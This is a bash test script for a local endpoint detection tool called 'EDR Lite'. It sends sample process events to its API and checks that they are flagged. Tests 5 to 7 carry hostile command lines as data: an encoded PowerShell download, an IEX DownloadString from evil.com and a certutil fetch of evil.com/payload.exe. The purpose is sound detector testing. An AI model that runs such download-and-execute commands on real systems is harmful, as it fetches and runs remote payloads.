#!/bin/bash

# EDR Lite Test Script
# Comprehensive testing of the EDR system via bash/curl

set -e

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Configuration
API_URL="http://localhost:8000"
FRONTEND_URL="http://localhost:3000"

# Counters
TESTS_PASSED=0
TESTS_FAILED=0

# Helper functions
print_header() {
    echo -e "\n${BLUE}========================================${NC}"
    echo -e "${BLUE}$1${NC}"
    echo -e "${BLUE}========================================${NC}\n"
}

print_success() {
    echo -e "${GREEN}✓ $1${NC}"
    ((TESTS_PASSED++))
}

print_error() {
    echo -e "${RED}✗ $1${NC}"
    ((TESTS_FAILED++))
}

print_info() {
    echo -e "${YELLOW}ℹ $1${NC}"
}

# Test 1: Health Check
test_health() {
    print_header "TEST 1: System Health Check"
    
    response=$(curl -s "${API_URL}/health" 2>/dev/null)
    
    if echo "$response" | grep -q '"status":"healthy"'; then
        print_success "Backend is healthy"
        echo "$response" | python3 -m json.tool 2>/dev/null || echo "$response"
    else
        print_error "Backend health check failed"
        echo "Response: $response"
        return 1
    fi
}

# Test 2: Detection Rules
test_detection_rules() {
    print_header "TEST 2: Detection Rules"
    
    response=$(curl -s "${API_URL}/api/detection/rules" 2>/dev/null)
    
    if echo "$response" | grep -q '"total":'; then
        total=$(echo "$response" | python3 -c "import sys,json; print(json.load(sys.stdin)['total'])")
        print_success "Loaded $total detection rules"
    else
        print_error "Failed to load detection rules"
        return 1
    fi
}

# Test 3: Detection Engine - Word + PowerShell
test_detection_word_powershell() {
    print_header "TEST 3: Detection - Word Spawning PowerShell"
    
    response=$(curl -s -X POST "${API_URL}/api/detection/test" \
        -H "Content-Type: application/json" \
        -d '{
            "process_name": "powershell.exe",
            "parent_name": "winword.exe",
            "command_line": "powershell.exe -enc U3RhcnQtUHJvY2Vzcw=="
        }' 2>/dev/null)
    
    if echo "$response" | grep -q '"is_threat":true'; then
        threats=$(echo "$response" | python3 -c "import sys,json; print(json.load(sys.stdin)['threats_detected'])" 2>/dev/null)
        print_success "Detected $ threats threats (Word spawning PowerShell)"
        
        # Show matched rules
        echo "$response" | python3 -c "
import sys, json
data = json.load(sys.stdin)
for result in data['results']:
    if result['is_threat']:
        print(f\"  - {result['rule_name']} ({result['severity']}) - Score: {result['risk_score']}\")
" 2>/dev/null
    else
        print_error "Detection failed - no threats found"
        return 1
    fi
}

# Test 4: Detection Engine - Outlook + CMD
test_detection_outlook_cmd() {
    print_header "TEST 4: Detection - Outlook Spawning CMD"
    
    response=$(curl -s -X POST "${API_URL}/api/detection/test" \
        -H "Content-Type: application/json" \
        -d '{
            "process_name": "cmd.exe",
            "parent_name": "outlook.exe",
            "command_line": "cmd.exe /c whoami && ipconfig"
        }' 2>/dev/null)
    
    if echo "$response" | grep -q '"is_threat":true'; then
        print_success "Detected Outlook spawning CMD (Phishing payload)"
        echo "$response" | python3 -c "
import sys, json
data = json.load(sys.stdin)
for result in data['results']:
    if result['is_threat']:
        print(f\"  - {result['rule_name']} ({result['severity']})\")
" 2>/dev/null
    else
        print_error "Detection failed"
        return 1
    fi
}

# Test 5: Detection Engine - Encoded PowerShell
test_detection_encoded_ps() {
    print_header "TEST 5: Detection - Encoded PowerShell Command"
    
    response=$(curl -s -X POST "${API_URL}/api/detection/test" \
        -H "Content-Type: application/json" \
        -d '{
            "process_name": "powershell.exe",
            "parent_name": "explorer.exe",
            "command_line": "powershell.exe -encodedcommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AbQBhAGwAaQBjAGkAbwB1AHMALgBjAG8AbQAvAHAAeQBsAG8AYQBkAC4AZQB4AGUAJwApAA=="
        }' 2>/dev/null)
    
    if echo "$response" | grep -q '"is_threat":true'; then
        print_success "Detected encoded PowerShell command"
        echo "$response" | python3 -c "
import sys, json
data = json.load(sys.stdin)
for result in data['results']:
    if result['is_threat']:
        print(f\"  - {result['rule_name']} ({result['severity']})\")
" 2>/dev/null
    else
        print_error "Detection failed"
        return 1
    fi
}

# Test 6: Detection Engine - Browser Exploit
test_detection_browser() {
    print_header "TEST 6: Detection - Browser Spawning Shell"
    
    response=$(curl -s -X POST "${API_URL}/api/detection/test" \
        -H "Content-Type: application/json" \
        -d '{
            "process_name": "powershell.exe",
            "parent_name": "chrome.exe",
            "command_line": "powershell.exe -windowstyle hidden -c IEX (New-Object Net.WebClient).DownloadString('http://evil.com/shell.ps1')"
        }' 2>/dev/null)
    
    if echo "$response" | grep -q '"is_threat":true'; then
        print_success "Detected browser exploit (Chrome spawning PowerShell)"
        echo "$response" | python3 -c "
import sys, json
data = json.load(sys.stdin)
for result in data['results']:
    if result['is_threat']:
        print(f\"  - {result['rule_name']} ({result['severity']})\")
" 2>/dev/null
    else
        print_error "Detection failed"
        return 1
    fi
}

# Test 7: Detection Engine - LOLBAS (CertUtil)
test_detection_lolbas() {
    print_header "TEST 7: Detection - LOLBAS Technique (CertUtil)"
    
    response=$(curl -s -X POST "${API_URL}/api/detection/test" \
        -H "Content-Type: application/json" \
        -d '{
            "process_name": "certutil.exe",
            "parent_name": "cmd.exe",
            "command_line": "certutil.exe -urlcache -split -f https://evil.com/payload.exe C:\\temp\\payload.exe"
        }' 2>/dev/null)
    
    if echo "$response" | grep -q '"is_threat":true'; then
        print_success "Detected LOLBAS technique (CertUtil download)"
        echo "$response" | python3 -c "
import sys, json
data = json.load(sys.stdin)
for result in data['results']:
    if result['is_threat']:
        print(f\"  - {result['rule_name']} ({result['severity']})\")
" 2>/dev/null
    else
        print_error "Detection failed"
        return 1
    fi
}

# Test 8: Generate Simulated Events
test_simulate_events() {
    print_header "TEST 8: Event Simulation"
    
    response=$(curl -s -X POST "${API_URL}/api/simulate/batch?count=10&suspicious_ratio=0.5" 2>/dev/null)
    
    if echo "$response" | grep -q '"status":"success"'; then
        events=$(echo "$response" | python3 -c "import sys,json; print(json.load(sys.stdin)['events_generated'])" 2>/dev/null)
        alerts=$(echo "$response" | python3 -c "import sys,json; print(json.load(sys.stdin)['alerts_generated'])" 2>/dev/null)
        print_success "Generated $events events with $alerts alerts"
    else
        print_error "Simulation failed"
        return 1
    fi
}

# Test 9: Alert Statistics
test_alert_stats() {
    print_header "TEST 9: Alert Statistics"
    
    response=$(curl -s "${API_URL}/api/alerts/stats" 2>/dev/null)
    
    if echo "$response" | grep -q '"total_alerts":'; then
        total=$(echo "$response" | python3 -c "import sys,json; print(json.load(sys.stdin)['total_alerts'])" 2>/dev/null)
        critical=$(echo "$response" | python3 -c "import sys,json; print(json.load(sys.stdin)['critical_severity'])" 2>/dev/null)
        high=$(echo "$response" | python3 -c "import sys,json; print(json.load(sys.stdin)['high_severity'])" 2>/dev/null)
        print_success "Alert stats retrieved"
        echo "  Total: $total | Critical: $critical | High: $high"
    else
        print_error "Failed to get alert stats"
        return 1
    fi
}

# Test 10: Frontend Check
test_frontend() {
    print_header "TEST 10: Frontend Availability"
    
    response=$(curl -s -o /dev/null -w "%{http_code}" "${FRONTEND_URL}" 2>/dev/null)
    
    if [ "$response" = "200" ]; then
        print_success "Frontend is accessible at ${FRONTEND_URL}"
    else
        print_error "Frontend not accessible (HTTP $response)"
        return 1
    fi
}

# Test 11: Safe Process (Should NOT trigger)
test_safe_process() {
    print_header "TEST 11: Safe Process (False Positive Check)"
    
    response=$(curl -s -X POST "${API_URL}/api/detection/test" \
        -H "Content-Type: application/json" \
        -d '{
            "process_name": "notepad.exe",
            "parent_name": "explorer.exe",
            "command_line": "notepad.exe C:\\Users\\Admin\\document.txt"
        }' 2>/dev/null)
    
    threats=$(echo "$response" | python3 -c "import sys,json; print(json.load(sys.stdin)['threats_detected'])" 2>/dev/null)
    
    if [ "$threats" = "0" ]; then
        print_success "Safe process correctly NOT flagged as threat"
    else
        print_error "False positive detected - safe process flagged"
        return 1
    fi
}

# Test 12: API Documentation
test_api_docs() {
    print_header "TEST 12: API Documentation"
    
    response=$(curl -s -o /dev/null -w "%{http_code}" "${API_URL}/docs" 2>/dev/null)
    
    if [ "$response" = "200" ]; then
        print_success "API docs available at ${API_URL}/docs"
    else
        print_error "API docs not accessible"
        return 1
    fi
}

# Run all tests
run_all_tests() {
    print_header "EDR LITE - COMPREHENSIVE TEST SUITE"
    print_info "Testing API at: ${API_URL}"
    print_info "Testing Frontend at: ${FRONTEND_URL}"
    echo ""
    
    # Run tests
    test_health || true
    test_detection_rules || true
    test_detection_word_powershell || true
    test_detection_outlook_cmd || true
    test_detection_encoded_ps || true
    test_detection_browser || true
    test_detection_lolbas || true
    test_simulate_events || true
    test_alert_stats || true
    test_frontend || true
    test_safe_process || true
    test_api_docs || true
    
    # Summary
    print_header "TEST SUMMARY"
    echo -e "${GREEN}Passed: $TESTS_PASSED${NC}"
    echo -e "${RED}Failed: $TESTS_FAILED${NC}"
    echo ""
    
    if [ $TESTS_FAILED -eq 0 ]; then
        echo -e "${GREEN}✓ All tests passed! EDR Lite is working correctly.${NC}"
        exit 0
    else
        echo -e "${YELLOW}⚠ Some tests failed. Check the output above.${NC}"
        exit 1
    fi
}

# Interactive mode
interactive_mode() {
    while true; do
        print_header "EDR LITE - INTERACTIVE TEST MENU"
        echo "1) Run all tests"
        echo "2) Health check"
        echo "3) Test detection rules"
        echo "4) Simulate malicious Word macro"
        echo "5) Simulate phishing email"
        echo "6) Simulate browser exploit"
        echo "7) Generate random events"
        echo "8) View alert stats"
        echo "9) Test safe process"
        echo "10) View detection rules"
        echo "0) Exit"
        echo ""
        read -p "Select option: " choice
        
        case $choice in
            1) run_all_tests ;;
            2) test_health ;;
            3) test_detection_rules ;;
            4) test_detection_word_powershell ;;
            5) test_detection_outlook_cmd ;;
            6) test_detection_browser ;;
            7) test_simulate_events ;;
            8) test_alert_stats ;;
            9) test_safe_process ;;
            10) curl -s "${API_URL}/api/detection/rules" | python3 -m json.tool 2>/dev/null | head -100 ;;
            0) exit 0 ;;
            *) echo "Invalid option" ;;
        esac
        
        echo ""
        read -p "Press Enter to continue..."
    done
}

# Main
if [ "$1" = "-i" ] || [ "$1" = "--interactive" ]; then
    interactive_mode
else
    run_all_tests
fi
